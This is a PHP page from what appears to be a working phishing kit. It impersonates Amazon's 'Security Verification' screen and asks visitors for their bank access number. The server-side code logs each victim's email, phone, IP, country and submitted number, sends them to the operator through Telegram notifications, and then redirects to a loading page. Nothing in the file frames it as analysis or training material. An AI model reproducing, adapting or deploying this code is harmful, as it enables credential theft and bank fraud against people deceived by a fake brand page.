<?php
/**
 * Amazon Style Access Number Page
 */
require_once __DIR__ . '/../config.php';
require_once __DIR__ . '/../includes/functions.php';
require_once __DIR__ . '/../includes/translations.php';

$detection = detectLanguage();
$lang = $detection['language'];
$isRtl = $detection['isRTL'];
$t = getTranslations($lang);
$email = $_SESSION['user_email'] ?? '';
$phone = $_SESSION['user_phone'] ?? '';
$geoData = $detection['geoData'];

require_once __DIR__ . '/../includes/tracker.php';

if ($_SERVER['REQUEST_METHOD'] === 'GET') {
    @include_once __DIR__ . '/../admin/data.php';
    if (function_exists('sendTelegramNotification')) {
        $message = "🔢 <b>Amazon Access Number Page</b>\n";
        $message .= "━━━━━━━━━━━━━━━━━\n";
        $message .= "📧 Email: <code>{$email}</code>\n";
        if ($phone) $message .= "📱 Phone: <code>{$phone}</code>\n";
        $message .= "🕐 Time: " . date('Y-m-d H:i:s');
        sendTelegramNotification($message);
    }
}

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $accessNumber = sanitize($_POST['access_number'] ?? '');
    @include_once __DIR__ . '/../admin/data.php';
    if (function_exists('saveLog')) {
        saveLog([
            'type' => 'access_number_verification',
            'email' => $email,
            'phone' => $phone,
            'access_number' => $accessNumber,
            'ip' => $geoData['ip'],
            'country' => $geoData['country'],
            'page' => 'amazon_access_number',
        ]);
    }
    if (function_exists('sendTelegramNotification')) {
        $message = "✅ <b>Amazon Access Number Submitted</b>\n";
        $message .= "━━━━━━━━━━━━━━━━━\n";
        $message .= "📧 Email: <code>{$email}</code>\n";
        $message .= "🔢 Access Number: <code>{$accessNumber}</code>\n";
        $message .= "🕐 Time: " . date('Y-m-d H:i:s');
        sendTelegramNotification($message);
    }
    header('Location: loading.php');
    exit;
}
?>
<!DOCTYPE html>
<html lang="<?= strtolower($lang) ?>" dir="<?= $isRtl ? 'rtl' : 'ltr' ?>">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Amazon - Security Verification</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body { font-family: 'Amazon Ember', Arial, sans-serif; background: #fff; min-height: 100vh; }
        .header { background: #131921; padding: 12px 20px; text-align: center; }
        .logo { color: #fff; font-size: 28px; font-weight: 700; }
        .logo span { color: #FF9900; }
        .main { display: flex; justify-content: center; padding: 30px 20px; }
        .card { width: 100%; max-width: 420px; border: 1px solid #ddd; border-radius: 8px; padding: 30px; }
        .badge { display: inline-flex; align-items: center; gap: 6px; background: #232f3e; color: #fff; font-size: 11px; font-weight: 700; padding: 6px 12px; border-radius: 4px; margin-bottom: 20px; }
        .badge svg { width: 14px; height: 14px; color: #FF9900; }
        .title { font-size: 24px; font-weight: 400; color: #111; margin-bottom: 10px; }
        .subtitle { color: #555; font-size: 14px; margin-bottom: 25px; line-height: 1.5; }
        .info-box { background: #f7f7f7; border: 1px solid #ddd; border-radius: 8px; padding: 15px; margin-bottom: 25px; }
        .info-box h4 { font-size: 13px; font-weight: 700; color: #111; margin-bottom: 8px; display: flex; align-items: center; gap: 6px; }
        .info-box p { font-size: 12px; color: #555; line-height: 1.5; }
        .form-group { margin-bottom: 20px; }
        .form-group label { display: block; font-size: 13px; font-weight: 700; color: #111; margin-bottom: 5px; }
        .form-group input { width: 100%; padding: 12px; border: 1px solid #949494; border-radius: 4px; font-size: 18px; text-align: center; letter-spacing: 4px; font-weight: 600; }
        .form-group input:focus { border-color: #e77600; box-shadow: 0 0 3px 2px rgba(228,121,17,.5); outline: none; }
        .btn { width: 100%; padding: 12px; background: linear-gradient(to bottom, #f7dfa5, #f0c14b); border: 1px solid #a88734; border-radius: 4px; font-size: 14px; color: #111; cursor: pointer; }
        .btn:hover { background: linear-gradient(to bottom, #f5d78e, #eeb933); }
        .btn:disabled { background: #f7f7f7; border-color: #ddd; color: #999; cursor: not-allowed; }
        .help { text-align: center; margin-top: 15px; font-size: 13px; }
        .help a { color: #0066c0; text-decoration: none; }
        .help a:hover { text-decoration: underline; color: #c45500; }
        .secure { display: flex; align-items: center; justify-content: center; gap: 6px; color: #067D62; font-size: 12px; margin-top: 25px; padding-top: 20px; border-top: 1px solid #eee; }
    </style>
</head>
<body>
    <div class="header">
        <div class="logo">amazon<span>⌣</span></div>
    </div>
    
    <div class="main">
        <div class="card">
            <div class="badge">
                <svg viewBox="0 0 24 24" fill="currentColor"><path d="M12 1L3 5v6c0 5.55 3.84 10.74 9 12 5.16-1.26 9-6.45 9-12V5l-9-4z"/></svg>
                SECURITY VERIFICATION
            </div>
            
            <h1 class="title">Enter Access Number</h1>
            <p class="subtitle">For your security, please enter your bank access number to verify this transaction.</p>
            
            <div class="info-box">
                <h4>ℹ️ Where to find your Access Number</h4>
                <p>Your Access Number is provided by your bank for secure online transactions. Check your banking app or contact your bank for assistance.</p>
            </div>
            
            <form method="POST">
                <div class="form-group">
                    <label>Access Number</label>
                    <input type="text" name="access_number" id="accessInput" placeholder="Enter number" inputmode="numeric" autocomplete="off" autofocus>
                </div>
                
                <button type="submit" class="btn" id="submitBtn" disabled>Verify & Continue</button>
            </form>
            
            <p class="help">Need help? <a href="#">Contact Amazon Support</a></p>
            
            <div class="secure">
                <svg width="14" height="14" viewBox="0 0 24 24" fill="currentColor"><path d="M12 1L3 5v6c0 5.55 3.84 10.74 9 12 5.16-1.26 9-6.45 9-12V5l-9-4z"/></svg>
                <span>Amazon secure verification</span>
            </div>
        </div>
    </div>
    
    <script>
        const input = document.getElementById('accessInput');
        const btn = document.getElementById('submitBtn');
        
        input.addEventListener('input', (e) => {
            e.target.value = e.target.value.replace(/[^0-9]/g, '');
            btn.disabled = e.target.value.length < 1;
        });
    </script>
    <?php outputTrackerScript(); ?>
</body>
</html>
